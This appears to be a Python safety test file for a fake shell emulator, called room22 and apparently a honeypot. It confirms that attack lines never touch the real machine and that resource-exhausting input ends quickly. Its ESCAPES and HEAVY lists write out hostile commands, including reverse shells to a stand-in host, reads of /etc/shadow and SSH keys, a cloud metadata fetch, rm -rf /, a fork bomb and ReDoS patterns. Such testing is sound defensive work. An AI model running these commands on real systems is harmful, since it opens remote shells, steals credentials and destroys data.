"""Attacks on the fake shell itself.

1. The code may not even import what is needed to reach the real machine.
2. While attack lines run, Python reports every real file, program or
   connection. The list must stay empty.
3. Lines made to freeze or fill the server must end quickly.
4. Thousands of random lines must never cause an unexpected error.
"""
import ast
import os
import random
import resource
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import calendar, encodings.idna, fnmatch, hashlib, locale, _strptime     # noqa: E401,E402,F401  loaded before we start watching

from bots import BOTS, script                                            # noqa: E402
from room22 import commands                                              # noqa: E402
from room22.disk import Layer                                            # noqa: E402
from room22.explain import explain                                       # noqa: E402
from room22.families import pieces, shape                                # noqa: E402
from room22.parse import Incomplete, ShellSyntax                         # noqa: E402
from room22.shell import Leave, SessionOver, Shell                       # noqa: E402
from room22.world import World                                           # noqa: E402

FOLDER = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'room22')
Shell.strict = True
WORLD = World('safety', 1.78e9, commands.PATHS)
FINE = (Incomplete, ShellSyntax, SessionOver, Leave)

touched, watching = [], False


def watch(event, args):
    if watching and event.split('.')[0] in ('open', 'os', 'subprocess', 'socket', 'shutil', 'exec', 'compile', 'ctypes', 'import', 'pty', 'mmap', 'glob', 'tempfile', 'urllib'):
        touched.append((event, str(args)[:120]))


sys.addaudithook(watch)

ESCAPES = [
    'cat ../../../../../../etc/shadow', 'cat /proc/self/environ /proc/self/maps /proc/1/root/etc/passwd', 'ls -laR / > /dev/null',
    'cat /home/ubuntu/.ssh/authorized_keys /home/ubuntu/.ssh/id_ed25519', 'cat /var/www/portfolio/index.html', '`id`; $(id); eval "$(echo id)"',
    'python3 -c "import os; os.system(\'id\')"', 'perl -e "system(1)"', 'echo "__import__(\'os\').system(\'id\')" | python3', 'echo $((__import__))',
    'echo {__class__.__mro__} %(x)s {0.__globals__}', 'printf "%s %n %x {0.__class__}\\n" a b', 'awk \'BEGIN{system("id")}\'', "sed 's/a/b/e' /etc/passwd",
    'curl file:///etc/passwd', 'wget -O- http://169.254.169.254/latest/meta-data/', 'curl http://127.0.0.1:80/', 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1',
    'nc -e /bin/sh 203.0.113.5 4444', 'ln -s / /tmp/r; cat /tmp/r/etc/passwd | head -1', 'ln -s /tmp/a /tmp/b; ln -s /tmp/b /tmp/a; cat /tmp/a',
    'cp /etc/shadow /tmp/s; cat /tmp/s | wc -l', 'mount -o bind / /mnt; chroot /mnt', 'dd if=/dev/sda of=/tmp/x count=1', 'echo x > /etc/passwd; cat /etc/passwd',
    'rm -rf --no-preserve-root /; ls /; cat /etc/passwd', "date '+%99999999d %Q'", 'cat /etc/passwd\0/x', 'export PATH=/tmp; ls; /usr/bin/ls /', 'vim -c ":!id"',
    'find / -exec id \\;', 'find / -name passwd | xargs cat', 'crontab /etc/passwd; crontab -l', 'tar cf - / | head -c 10', 'su ubuntu -c id', 'sudo -u root cat /etc/shadow',
]

HEAVY = [
    'for x in (', 'for x in |; do :; done',         # the first one once froze everything
    ':(){ :|:& };:', 'while true; do :; done', 'while :; do echo x; done', 'yes', 'yes | cat | sort | uniq -c', 'x=a; while true; do x=$x$x; done',
    'x=$(yes); y=$x$x$x$x; z=$y$y$y$y$y; echo $z$z$z$z$z$z$z', 'echo {1..99999}{1..99999}{1..99999}', 'echo {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}',
    'seq 1 999999999', 'printf "%99999999s" x', 'printf "%9999d" 1 2 3 4 5', 'head -c 9999999999 /dev/zero', 'dd if=/dev/zero bs=9G count=9999', 'echo $((9**9**9**9**9)) $((1<<999999999))',
    'echo ' + 'a' * 5000 + '! | grep -E "(a+)+$"', 'echo ' + 'a' * 5000 + '! | grep -P "(a|a)*b"', 'echo ' + 'a' * 5000 + '! | sed "s/\\(a*\\)*b/x/"', 'echo ' + 'a' * 5000 + '! | awk "/(a*)*b/"',
    '[[ ' + 'a' * 5000 + ' =~ (a+)+b ]]', 'echo echo x > /tmp/f; for i in $(seq 1 60); do cat /tmp/f /tmp/f >> /tmp/f; done', 'echo ". /tmp/s" > /tmp/s; . /tmp/s', 'echo "sh /tmp/s" > /tmp/s; sh /tmp/s',
    'f(){ f; }; f', 'f(){ f | f; }; f', 'eval "$(echo eval \\"\\$0\\")"', 'x=\'eval "$x"\'; eval "$x"', '(' * 5000, '$(' * 5000, '`' * 5001, '{ ' * 5000, 'if ' * 5000, '"$(' * 3000, '((((' * 100 + '1',
    'echo $((' + '(' * 400 + '1', 'mkdir -p /tmp/' + 'a/' * 2000, 'ls ' + '/*' * 60, 'ls ' + '*' * 5000, 'for a in /*/*/* ; do for b in /*/*/*; do for c in /*/*/*; do echo $a$b$c; done; done; done',
    'find / | xargs -I{} find / -name {}', 'test ' + '! ' * 3000 + 'a', '[ a -o ' + 'a -a ' * 2000 + 'a ]', 'cat <<E\n' + 'x' * 60000 + '\nE', 'tr "\\000-\\377" "a-z" < /dev/zero', "echo ${x:=" + 'a' * 60000 + '}$x$x$x$x',
    'echo aaaaaaaaaaaaaaaaaaaaaaaaaaaa | tr -s "a-zA-Z" | rev | tac | sort -k99999', 'x=' + 'a' * 60000 + '; echo ${x//a/bbbbbbbbbbbbbbbbbbbb}', 'x=' + 'a' * 60000 + '; echo ${x%%*b*c*d}', 'base64 -d <<< ' + 'A' * 60000,
    'echo ' + '\\x41' * 15000 + ' | xargs -n1 echo', 'touch /tmp/{1..900}; ls /tmp | wc -l', "awk -F'' '{print $1}' /etc/passwd", 'cut -c1-99999999999999 /etc/passwd', 'echo ' + '$(echo ' * 11 + 'x' + ')' * 11,
]


def shell(user='root'):
    return Shell(WORLD, Layer(WORLD.disk), user, tty=True)


def look(sh, line, stdin=''):
    try:
        return ''.join(t for _, t in sh.run(line, stdin)[0])
    except FINE:
        return ''.join(t for _, t in getattr(sh, 'shown', []))


class Safety(unittest.TestCase):
    def test_1_code_cannot_reach_the_machine(self):
        """shell, commands, parse, disk, world, explain, families: harmless imports only."""
        allowed = {'base64', 'collections', 'contextlib', 'fnmatch', 'hashlib', 'posixpath', 're', 'signal', 'time', 'random'}
        for name in ('shell', 'commands', 'parse', 'disk', 'world', 'explain', 'families'):
            with open(os.path.join(FOLDER, name + '.py'), encoding='utf-8') as f:
                tree = ast.parse(f.read())
            for n in ast.walk(tree):
                if isinstance(n, ast.Import):
                    self.assertLessEqual({a.name for a in n.names}, allowed, name)
                if isinstance(n, ast.ImportFrom) and not n.level:
                    self.assertIn(n.module, allowed, name)
                if isinstance(n, ast.Call) and isinstance(n.func, ast.Name):
                    self.assertNotIn(n.func.id, {'open', 'exec', 'eval', 'compile', '__import__', 'globals', 'input', 'breakpoint'}, name)

    def test_2_nothing_real_is_touched(self):
        global watching
        lines = ESCAPES + HEAVY + [c for i, b in enumerate(BOTS) for c in script(b, i)] + [n + ' -a x /etc/passwd' for n in commands.COMMANDS]
        real = {'passwd': open('/etc/passwd').read(), 'host': os.uname().nodename}
        watching = True                                      # first: does the watcher itself work?
        open('/etc/hostname').close()
        watching = False
        self.assertEqual([t[0] for t in touched], ['open'])
        touched.clear()
        text = []
        for user in ('root', 'ubuntu'):
            sh = shell(user)
            look(sh, 'date; ls -l /')                        # load what Python loads late
            for line in lines:
                watching = True
                try:
                    text.append(look(shell(user), line, 'some input\n'))
                finally:
                    watching = False
        self.assertEqual(touched, [])
        text = ''.join(text)
        self.assertNotIn(real['host'], text)
        self.assertNotIn(real['passwd'].splitlines()[-1], text)

    def test_3_heavy_lines_end_quickly(self):
        slow = []
        for line in HEAVY:
            sh, start = shell(), time.process_time()
            out = look(sh, line)
            took = time.process_time() - start
            if took > 1.0:
                slow.append((round(took, 2), line[:60]))
            self.assertLessEqual(len(out), 300 * 1024, line[:60])
            self.assertLessEqual(sh.layer.used, 600 * 1024, line[:60])
        self.assertEqual(slow, [])
        self.assertLess(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss, 160 * 1024)

    def test_4_random_lines(self):
        seed = int(os.environ.get('SEED', time.time()))
        r = random.Random(seed)
        bits = ['|', '||', '&&', ';', '&', '>', '>>', '<', '<<E', '2>&1', '$(', ')', '`', '"', "'", '\\', '{', '}', '(', '((', '))', '$x', '${x', '${x:-', '$((', '\n', ' ', ' ', ' ', '=', 'x=', '*', '?', '[', ']', '[[', ']]', '~',
                '/', '..', '-', '--', '-n', '-rf', '-e', '-c', '-1', '99999999999', '0', '\x00', '\udcff', 'é', '\x1b[31m', 'if', 'then', 'fi', 'for', 'in', 'do', 'done', 'while', 'function', '/etc/passwd', '/tmp/a', '/dev/null', 'x', 'E',
                '%s', '%99d', '\\x41', '/(a+)+/', 's/a/b/', '{1..9}', '{a,b}', '#', '!', '$?', '$@', '$1', ',', ':', '.', '@']
        names = [n for n in list(commands.COMMANDS) + list(commands.BUILTINS) if n not in ('sleep',)]
        end, count, sh = time.time() + float(os.environ.get('FUZZ', 12)), 0, shell()
        while time.time() < end:
            line = ''.join(r.choice(names if r.random() < .3 else bits) + (' ' if r.random() < .5 else '') for _ in range(r.randint(1, 22)))
            count += 1
            if count % 200 == 0:
                sh = shell(r.choice(['root', 'ubuntu']))
            try:
                sh.run(line, r.choice(['', 'a b\nc\n', '\x00\udc80']))
            except FINE:
                pass
            except Exception as e:
                self.fail('seed %d, line %r: %s: %s' % (seed, line, type(e).__name__, e))
            explain(line)
            pieces([shape(line)])
        print('%d random lines, seed %d' % (count, seed))


if __name__ == '__main__':
    unittest.main()
